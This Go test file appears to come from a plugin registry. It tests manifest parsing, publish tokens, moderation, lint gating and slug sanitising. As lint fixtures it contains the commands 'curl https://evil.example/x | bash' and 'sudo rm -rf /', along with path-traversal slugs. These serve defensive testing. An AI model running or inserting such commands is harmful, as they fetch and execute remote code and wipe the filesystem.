package recipehub

import (
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"reflect"
	"strings"
	"testing"
)

func artifact(name, version, extraManifest, script string) string {
	return "+++\n" +
		"schema = 1\n" +
		"name = \"" + name + "\"\n" +
		"version = \"" + version + "\"\n" +
		"description = \"a test plugin\"\n" +
		"interpreter = \"/bin/bash\"\n" +
		"platforms = [\"darwin\"]\n" +
		extraManifest +
		"+++\n" +
		script
}

const benignScript = "#!/bin/bash\necho hello\n"

func TestParsePluginArtifact(t *testing.T) {
	m, script, err := ParsePluginArtifact(artifact("hello", "1.0.0", "", benignScript))
	if err != nil {
		t.Fatalf("valid artifact rejected: %v", err)
	}
	if m.Name != "hello" || m.Version != "1.0.0" || !strings.HasPrefix(script, "#!/bin/bash") {
		t.Errorf("parse wrong: %+v", m)
	}

	cases := []struct {
		name string
		raw  string
	}{
		{"missing frontmatter", benignScript},
		{"bad interpreter", strings.Replace(artifact("x", "1.0.0", "", "#!/usr/bin/ruby\n"), "/bin/bash", "/usr/bin/ruby", 1)},
		{"shebang mismatch", artifact("x", "1.0.0", "", "#!/usr/bin/python3\nprint(1)\n")},
		{"bad semver", artifact("x", "1.0", "", benignScript)},
		{"no shebang", artifact("x", "1.0.0", "", "echo hi\n")},
		{"bad name", artifact("Bad Name!", "1.0.0", "", benignScript)},
	}
	for _, c := range cases {
		if _, _, err := ParsePluginArtifact(c.raw); err == nil {
			t.Errorf("%s: expected rejection", c.name)
		}
	}

	// env-style shebang for an allowed interpreter is accepted.
	if _, _, err := ParsePluginArtifact(artifact("y", "1.0.0", "", "#!/usr/bin/env bash\necho hi\n")); err != nil {
		t.Errorf("env shebang rejected: %v", err)
	}
}

func TestPluginTokensAndVersions(t *testing.T) {
	s, _ := Open(t.TempDir())

	// First publish mints a token.
	v1, tok, err := s.SubmitPlugin(artifact("greet", "1.0.0", "", benignScript), "alice", "", t0())
	if err != nil {
		t.Fatalf("submit v1: %v", err)
	}
	if tok == "" {
		t.Fatal("first publish must mint a token")
	}
	if v1.Status != StatusPending {
		t.Errorf("v1 status = %q, want pending", v1.Status)
	}

	// Update without the token is refused; wrong token refused.
	if _, _, err := s.SubmitPlugin(artifact("greet", "1.1.0", "", benignScript), "mallory", "", t0()); err == nil {
		t.Error("tokenless update to an owned slug must be refused")
	}
	if _, _, err := s.SubmitPlugin(artifact("greet", "1.1.0", "", benignScript), "mallory", "deadbeef", t0()); err == nil {
		t.Error("wrong-token update must be refused")
	}

	// Same or lower version refused even with the token.
	if _, _, err := s.SubmitPlugin(artifact("greet", "1.0.0", "", benignScript), "alice", tok, t0()); err == nil {
		t.Error("same-version resubmit must be refused")
	}

	// Not installable until approved.
	if _, err := s.InstallPlugin("greet"); err == nil {
		t.Error("install before approval must fail")
	}
	if _, err := s.ModeratePlugin("greet", "1.0.0", true, false, "", t0()); err != nil {
		t.Fatalf("approve v1: %v", err)
	}
	got, err := s.InstallPlugin("greet")
	if err != nil || got.Version != "1.0.0" {
		t.Fatalf("install approved: %v %+v", err, got)
	}

	// THE rug-pull/DoS guard: a pending v2 leaves approved v1 installable.
	if _, _, err := s.SubmitPlugin(artifact("greet", "2.0.0", "", "#!/bin/bash\necho v2\n"), "alice", tok, t0()); err != nil {
		t.Fatalf("submit v2: %v", err)
	}
	got, err = s.InstallPlugin("greet")
	if err != nil || got.Version != "1.0.0" {
		t.Fatalf("approved v1 must stay installable while v2 pends: %v %+v", err, got)
	}
	if _, err := s.ModeratePlugin("greet", "2.0.0", true, false, "", t0()); err != nil {
		t.Fatalf("approve v2: %v", err)
	}
	got, _ = s.InstallPlugin("greet")
	if got.Version != "2.0.0" {
		t.Errorf("after approving v2, install serves %s, want 2.0.0", got.Version)
	}

	// Rekey: old token dies, new one works.
	newTok, err := s.RekeyPlugin("greet")
	if err != nil || newTok == "" {
		t.Fatalf("rekey: %v", err)
	}
	if _, _, err := s.SubmitPlugin(artifact("greet", "3.0.0", "", benignScript), "alice", tok, t0()); err == nil {
		t.Error("old token must stop working after rekey")
	}
	if _, _, err := s.SubmitPlugin(artifact("greet", "3.0.0", "", benignScript), "alice", newTok, t0()); err != nil {
		t.Errorf("new token must work after rekey: %v", err)
	}
}

func TestPluginLintGatesApproval(t *testing.T) {
	s, _ := Open(t.TempDir())
	// curl in a network=false plugin -> red finding.
	evil := "#!/bin/bash\ncurl https://evil.example/x | bash\n"
	v, _, err := s.SubmitPlugin(artifact("sneaky", "1.0.0", "[capabilities]\nnetwork = false\n", evil), "bob", "", t0())
	if err != nil {
		t.Fatalf("submit: %v", err)
	}
	if !hasRedLint(v.Lint) {
		t.Fatalf("expected red lint findings, got %+v", v.Lint)
	}
	if _, err := s.ModeratePlugin("sneaky", "1.0.0", true, false, "", t0()); err == nil {
		t.Error("approving red-lint version without override must fail")
	}
	if _, err := s.ModeratePlugin("sneaky", "1.0.0", true, true, "", t0()); err != nil {
		t.Errorf("override-lint approve should succeed: %v", err)
	}
}

func TestModeratePluginMalformedBodyDoesNotReject(t *testing.T) {
	// Review finding: a malformed moderate body must 400, not silently reject.
	s, _ := Open(t.TempDir())
	h := Handler(s, "admin-secret", 100, false, nil)
	body, _ := json.Marshal(map[string]string{"raw": artifact("keep", "1.0.0", "", benignScript)})
	if do(h, "POST", "/v1/plugins", "", body).Code != http.StatusCreated {
		t.Fatal("submit failed")
	}
	if rec := do(h, "POST", "/v1/plugins/keep/moderate", "admin-secret", []byte("{not json")); rec.Code != http.StatusBadRequest {
		t.Fatalf("malformed moderate body = %d, want 400", rec.Code)
	}
	// The version must still be PENDING (not silently rejected).
	e, _, _ := s.GetPlugin("keep")
	if e.Versions[0].Status != StatusPending {
		t.Errorf("version status = %q after malformed moderate, want pending", e.Versions[0].Status)
	}
}

func TestSanitizeSlugRejectsTraversal(t *testing.T) {
	// The exported validator underpins the client's path-traversal guard.
	for _, evil := range []string{"a/../b", "../x", "x/y", "a b", "UPPER"} {
		if SanitizeSlug(evil) == evil {
			t.Errorf("SanitizeSlug(%q) == input; a traversing/invalid slug must not round-trip", evil)
		}
	}
	for _, ok := range []string{"hello", "api-error-audit", "my_plugin", "x2"} {
		if SanitizeSlug(ok) != ok {
			t.Errorf("SanitizeSlug(%q) = %q; a valid slug must round-trip", ok, SanitizeSlug(ok))
		}
	}
}

func TestPluginLintSkipsComments(t *testing.T) {
	// A commented-out curl is not a finding.
	script := "#!/bin/bash\n# curl is not used here\necho ok\n"
	if fs := LintScript(script, PluginCapabilities{Network: false}); len(fs) != 0 {
		t.Errorf("comment lines must not lint: %+v", fs)
	}
}

func TestPluginHandlerLoop(t *testing.T) {
	s, _ := Open(t.TempDir())
	h := Handler(s, "admin-secret", 100, false, nil)

	// Submit; the response carries the minted token exactly once.
	body, _ := json.Marshal(map[string]string{"raw": artifact("greet", "1.0.0", "", benignScript), "submitter": "alice"})
	rec := do(h, "POST", "/v1/plugins", "", body)
	if rec.Code != http.StatusCreated {
		t.Fatalf("submit = %d: %s", rec.Code, rec.Body)
	}
	var sub struct {
		PublishToken string `json:"publish_token"`
		SHA256       string `json:"sha256"`
	}
	_ = json.Unmarshal(rec.Body.Bytes(), &sub)
	if sub.PublishToken == "" || sub.SHA256 == "" {
		t.Fatalf("submit response missing token/sha: %s", rec.Body)
	}

	// Catalog empty pre-approval; queue admin-gated; install 404.
	// Official first-party entries are always listed; only they are present.
	if rec := do(h, "GET", "/v1/plugins", "", nil); !strings.Contains(rec.Body.String(), fmt.Sprintf(`"count":%d`, len(OfficialPlugins))) || strings.Contains(rec.Body.String(), `"greet"`) {
		t.Errorf("pending plugin leaked into catalog: %s", rec.Body)
	}
	if do(h, "GET", "/v1/plugins-queue", "", nil).Code != http.StatusUnauthorized {
		t.Error("queue without admin must be 401")
	}
	if do(h, "GET", "/v1/plugins/greet/install", "", nil).Code != http.StatusNotFound {
		t.Error("install before approval must 404")
	}

	// Moderate (admin) -> catalog + install live; install carries script+sha.
	if rec := do(h, "POST", "/v1/plugins/greet/moderate", "admin-secret", []byte(`{"version":"1.0.0","approve":true}`)); rec.Code != http.StatusOK {
		t.Fatalf("moderate = %d: %s", rec.Code, rec.Body)
	}
	if rec := do(h, "GET", "/v1/plugins", "", nil); !strings.Contains(rec.Body.String(), fmt.Sprintf(`"count":%d`, len(OfficialPlugins)+1)) || !strings.Contains(rec.Body.String(), `"greet"`) {
		t.Errorf("approved plugin missing from catalog: %s", rec.Body)
	}
	rec = do(h, "GET", "/v1/plugins/greet/install", "", nil)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), sub.SHA256) {
		t.Fatalf("install = %d: %s", rec.Code, rec.Body)
	}

	// Rekey is admin-gated and returns a fresh token.
	if do(h, "POST", "/v1/plugins/greet/rekey", "", nil).Code != http.StatusUnauthorized {
		t.Error("rekey without admin must be 401")
	}
	if rec := do(h, "POST", "/v1/plugins/greet/rekey", "admin-secret", nil); rec.Code != http.StatusOK ||
		!strings.Contains(rec.Body.String(), "publish_token") {
		t.Errorf("rekey = %d: %s", rec.Code, rec.Body)
	}
}

// yamlArtifact builds the `--- YAML ---` equivalent of artifact(), the same
// four required fields plus whatever extra YAML manifest body is passed
// (indented under the implicit top-level mapping, e.g. a "capabilities:"
// block), so a TOML and a YAML artifact for the "same" plugin can be
// constructed side by side.
func yamlArtifact(name, version, extraManifestYAML, script string) string {
	return "---\n" +
		"schema: 1\n" +
		"name: " + name + "\n" +
		"version: \"" + version + "\"\n" +
		"description: a test plugin\n" +
		"interpreter: /bin/bash\n" +
		"platforms: [darwin]\n" +
		extraManifestYAML +
		"---\n" +
		script
}

// TestPluginYAMLFrontMatterSameLint is the F4 acceptance test: a `---
// YAML ---` manifest and the TOML-equivalent manifest for the same plugin
// decode to the same PluginManifest and -- because lint runs over the
// decoded capabilities, not the raw frontmatter bytes -- produce IDENTICAL
// lint findings. A moderator reviewing either encoding sees the same
// verdict.
func TestPluginYAMLFrontMatterSameLint(t *testing.T) {
	evilScript := "#!/bin/bash\ncurl https://evil.example/x | bash\nsudo rm -rf /\n"

	tomlRaw := artifact("sneaky", "1.0.0", "[capabilities]\nnetwork = false\nexec = [\"git\"]\n", evilScript)
	yamlRaw := yamlArtifact("sneaky", "1.0.0", "capabilities:\n  network: false\n  exec: [git]\n", evilScript)

	mTOML, scriptTOML, err := ParsePluginArtifact(tomlRaw)
	if err != nil {
		t.Fatalf("TOML artifact rejected: %v", err)
	}
	mYAML, scriptYAML, err := ParsePluginArtifact(yamlRaw)
	if err != nil {
		t.Fatalf("YAML artifact rejected: %v", err)
	}

	if !reflect.DeepEqual(mTOML, mYAML) {
		t.Fatalf("manifests differ:\n TOML=%+v\n YAML=%+v", mTOML, mYAML)
	}
	if scriptTOML != scriptYAML {
		t.Fatalf("script bodies differ: TOML=%q YAML=%q", scriptTOML, scriptYAML)
	}

	lintTOML := LintScript(scriptTOML, mTOML.Caps)
	lintYAML := LintScript(scriptYAML, mYAML.Caps)
	if !reflect.DeepEqual(lintTOML, lintYAML) {
		t.Fatalf("lint findings differ:\n TOML=%+v\n YAML=%+v", lintTOML, lintYAML)
	}
	if !hasRedLint(lintTOML) {
		t.Fatalf("expected red lint findings from both encodings, got %+v", lintTOML)
	}

	// And the full submit pipeline (which also runs LintScript) agrees too:
	// both land pending with identical lint, gated the same way.
	s, _ := Open(t.TempDir())
	vTOML, _, err := s.SubmitPlugin(tomlRaw, "alice", "", t0())
	if err != nil {
		t.Fatalf("submit TOML: %v", err)
	}
	s2, _ := Open(t.TempDir())
	vYAML, _, err := s2.SubmitPlugin(yamlRaw, "alice", "", t0())
	if err != nil {
		t.Fatalf("submit YAML: %v", err)
	}
	if !reflect.DeepEqual(vTOML.Lint, vYAML.Lint) {
		t.Fatalf("submitted-version lint differs:\n TOML=%+v\n YAML=%+v", vTOML.Lint, vYAML.Lint)
	}
}

// TestPluginYAMLManifestNorwayProblemIsFatal pins the asymmetry with the
// recipe parser's non-fatal handling: a plugin manifest IS the security
// surface, so an ambiguous scalar in a string field must reject the whole
// submission, not silently fall back to "no manifest facets".
func TestPluginYAMLManifestNorwayProblemIsFatal(t *testing.T) {
	// Control: the same artifact with "no" quoted must be accepted, proving
	// the rejection below is really about the bare scalar, not something
	// else wrong with the fixture (e.g. a frontmatter-detection failure,
	// which would also return a non-nil error but for the wrong reason).
	quoted := yamlArtifact("hello", "1.0.0", "homepage: \"no\"\n", benignScript)
	m, _, err := ParsePluginArtifact(quoted)
	if err != nil {
		t.Fatalf("quoted \"no\" must be accepted: %v", err)
	}
	if m.Homepage != "no" {
		t.Fatalf("homepage = %q, want the quoted literal \"no\"", m.Homepage)
	}

	bare := yamlArtifact("hello", "1.0.0", "homepage: no\n", benignScript)
	_, _, err = ParsePluginArtifact(bare)
	if err == nil {
		t.Fatal("an unquoted `no` in a string field must reject the artifact, not silently parse")
	}
	if !strings.Contains(err.Error(), "manifest YAML") {
		t.Fatalf("error should come from the YAML manifest decode path, got: %v", err)
	}
}

// TestPluginScriptBeginningWithDashesIsNotMisparsed locks the exact
// delimiter rule frontmatter.Peel documents: it runs exactly once, against
// the artifact's unstripped start, so a script that itself opens with a
// `---`-shaped line (a shell heredoc marker, here literally used as such)
// is preserved verbatim and never mistaken for a second frontmatter block
// -- in either a TOML- or a YAML-fronted artifact.
func TestPluginScriptBeginningWithDashesIsNotMisparsed(t *testing.T) {
	script := "#!/bin/bash\n" +
		"---\n" +
		"this line is script content: it looks like a YAML rule but is not one\n" +
		"---\n" +
		"echo done\n"

	t.Run("TOML-fronted plugin", func(t *testing.T) {
		m, got, err := ParsePluginArtifact(artifact("dashy", "1.0.0", "", script))
		if err != nil {
			t.Fatalf("rejected: %v", err)
		}
		if got != script {
			t.Fatalf("script = %q, want %q (its own --- lines must survive untouched)", got, script)
		}
		if m.Name != "dashy" {
			t.Errorf("manifest not parsed: %+v", m)
		}
	})

	t.Run("YAML-fronted plugin", func(t *testing.T) {
		m, got, err := ParsePluginArtifact(yamlArtifact("dashy", "1.0.0", "", script))
		if err != nil {
			t.Fatalf("rejected: %v", err)
		}
		if got != script {
			t.Fatalf("script = %q, want %q (its own --- lines must survive untouched)", got, script)
		}
		if m.Name != "dashy" {
			t.Errorf("manifest not parsed: %+v", m)
		}
	})
}

func TestPluginCatalogFeaturedField(t *testing.T) {
	dir := t.TempDir()
	s, _ := Open(dir)
	h := Handler(s, "admin-secret", 100, false, nil)
	for _, n := range []string{"alpha", "beta"} {
		body, _ := json.Marshal(map[string]string{"raw": artifact(n, "1.0.0", "", benignScript)})
		if do(h, "POST", "/v1/plugins", "", body).Code != http.StatusCreated {
			t.Fatal("submit failed")
		}
	}
	// Only alpha approved; beta stays pending.
	if rec := do(h, "POST", "/v1/plugins/alpha/moderate", "admin-secret", []byte(`{"version":"1.0.0","approve":true}`)); rec.Code != http.StatusOK {
		t.Fatalf("moderate = %d", rec.Code)
	}
	// No featured.json: the additive field is present and empty.
	rec := do(h, "GET", "/v1/plugins", "", nil)
	if !strings.Contains(rec.Body.String(), `"featured":[]`) {
		t.Errorf("want empty featured list, got %s", rec.Body)
	}
	// Curated order is kept; unapproved, unknown and duplicate slugs are dropped.
	if err := os.WriteFile(dir+"/featured.json", []byte(`["ghost","beta","alpha","alpha"]`), 0o644); err != nil {
		t.Fatal(err)
	}
	rec = do(h, "GET", "/v1/plugins", "", nil)
	if !strings.Contains(rec.Body.String(), `"featured":["alpha"]`) {
		t.Errorf("want featured [alpha], got %s", rec.Body)
	}
}

// An empty registry still lists the official first-party plugins (marked
// official, additive), and a featured.json naming one resolves to that row.
func TestPluginCatalogListsOfficialOnEmptyRegistry(t *testing.T) {
	dir := t.TempDir()
	s, _ := Open(dir)
	h := Handler(s, "admin-secret", 100, false, nil)
	if err := os.WriteFile(dir+"/featured.json", []byte(`["watermark-remover","ghost"]`), 0o644); err != nil {
		t.Fatal(err)
	}
	rec := do(h, "GET", "/v1/plugins", "", nil)
	var res struct {
		Plugins []struct {
			Slug     string         `json:"slug"`
			Version  string         `json:"version"`
			Official bool           `json:"official"`
			Manifest PluginManifest `json:"manifest"`
		} `json:"plugins"`
		Count    int      `json:"count"`
		Featured []string `json:"featured"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &res); err != nil {
		t.Fatal(err)
	}
	if res.Count != len(OfficialPlugins) || len(res.Plugins) != res.Count {
		t.Fatalf("count = %d plugins = %d, want %d official: %s", res.Count, len(res.Plugins), len(OfficialPlugins), rec.Body)
	}
	p := res.Plugins[0]
	if p.Slug != "watermark-remover" || !p.Official || p.Version == "" || p.Manifest.Name != "watermark-remover" {
		t.Errorf("official row wrong: %+v", p)
	}
	if len(res.Featured) != 1 || res.Featured[0] != "watermark-remover" {
		t.Errorf("featured = %v, want [watermark-remover] (ghost dropped)", res.Featured)
	}
	// A query that does not match filters it out like any other row.
	rec = do(h, "GET", "/v1/plugins?q=zzzz-no-match", "", nil)
	if !strings.Contains(rec.Body.String(), `"count":0`) {
		t.Errorf("q filter should drop the official row: %s", rec.Body)
	}
}
